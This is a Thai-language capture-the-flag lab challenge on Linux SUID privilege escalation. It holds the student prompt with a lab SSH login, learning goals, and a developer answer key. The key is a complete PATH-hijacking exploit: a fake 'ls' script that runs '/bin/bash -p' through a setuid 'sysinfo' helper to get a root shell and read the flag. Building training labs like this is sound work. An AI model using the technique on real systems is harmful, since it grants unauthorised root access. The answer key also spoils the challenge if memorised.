# Challenge: SUID Privilege Escalation

**หมวด:** OS / Linux Privilege Escalation
**ความยาก:** Easy-Medium
**วิธีเข้าถึง:** SSH

## โจทย์ (สิ่งที่โชว์ให้ผู้เรียนเห็น)

คุณได้รับบัญชีผู้ใช้ทั่วไปสำหรับเซิร์ฟเวอร์เครื่องหนึ่งแล้ว จงหาทางยกระดับสิทธิ์เป็น root
เพื่ออ่านไฟล์ `/root/flag.txt`

```
ssh player@<target-ip> -p <assigned-port>
password: player123
```

> คำใบ้: ผู้ดูแลระบบมักเขียน script เครื่องมือช่วยเหลือไว้ใช้เอง ลองหาดูว่ามี
> โปรแกรมไหนที่ "รันได้ด้วยสิทธิ์สูงกว่าปกติ" อยู่บ้าง (`find / -perm -4000 2>/dev/null`)

## สิ่งที่ผู้เรียนต้องเรียนรู้

1. การค้นหา SUID binary ในระบบ
2. การวิเคราะห์ว่า binary นั้นเรียกคำสั่งภายในอย่างไร (strings / strace)
3. แนวคิดเรื่อง `$PATH` hijacking เมื่อโปรแกรมเรียกคำสั่งแบบไม่ระบุ full path
4. (สำหรับอาจารย์/กรรมการ) นี่คือตัวอย่าง "OS-level misconfiguration" ไม่ใช่ kernel
   exploit เพราะ container แชร์ kernel กับ host — ตามที่ระบุไว้ใน scope ของโครงการ

## Solution (สำหรับทีมพัฒนา ใช้เช็คว่า challenge ยัง solve ได้จริง)

```bash
ssh player@target -p <port>
# password: player123 (โหมด dev) หรือรหัสสุ่มที่ Lab Manager แจ้ง (โหมด prod)
mkdir -p /tmp/evil && cd /tmp/evil
echo '#!/bin/bash' > ls
echo '/bin/bash -p' >> ls      # -p = รักษาสิทธิ์ root ที่ sysinfo ยกให้ ไม่ให้ bash ลดสิทธิ์
chmod +x ls
export PATH=/tmp/evil:$PATH    # วาง /tmp/evil ไว้ "หน้า" PATH เพื่อให้ ls ปลอมถูกเรียกก่อน
/usr/local/bin/sysinfo         # sysinfo เรียก execlp("ls",...) -> เจอ ls ปลอมของเรา (เป็น root)
# ได้ root shell แล้ว ลองพิมพ์ id จะเห็น uid=0(root)
cat /root/flag.txt
```

> หมายเหตุสำหรับทีม: วิธีอ่าน flag จะใช้ fake `ls` ที่สั่ง `cat /root/flag.txt` ตรงๆ
> หรือเปิด root shell ด้วย `/bin/bash -p` ก็ได้ ทั้งสองทางได้สิทธิ์ root เพราะ
> ตัว `sysinfo` เรียก `setuid(0)` ก่อน execlp อยู่แล้ว
